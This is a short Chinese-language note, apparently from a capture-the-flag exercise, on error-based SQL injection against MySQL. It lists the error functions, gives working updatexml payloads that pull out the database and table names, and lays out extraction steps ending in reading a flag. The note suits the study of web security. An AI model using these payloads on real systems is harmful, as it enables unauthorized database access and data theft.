# 报错注入

- **原理**：页面会把数据库报错信息回显出来，利用报错函数把查询结果带进报错提示中输出，适用于无直接回显位的场景。
- **常用函数 / 姿势（MySQL）**：
  - `updatexml(1,concat(0x7e,(查询语句),0x7e),1)`
  - `extractvalue(1,concat(0x7e,(查询语句)))`
  - `floor()+rand()+group by` 报错
  - `exp()` 数值溢出报错
- **典型 payload**：
  - 爆库：`1 and updatexml(1,concat(0x7e,database(),0x7e),1)`
  - 爆表：`1 and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1)`
- **步骤**：
  1. 触发报错并确认错误内容回显；
  2. 用报错函数把库名 / 表名 / 列名带入报错；
  3. 注意报错长度限制（updatexml 约 32 字符），必要时 `substr` 分段；
  4. 读出 flag。
- **Flag**：`________`
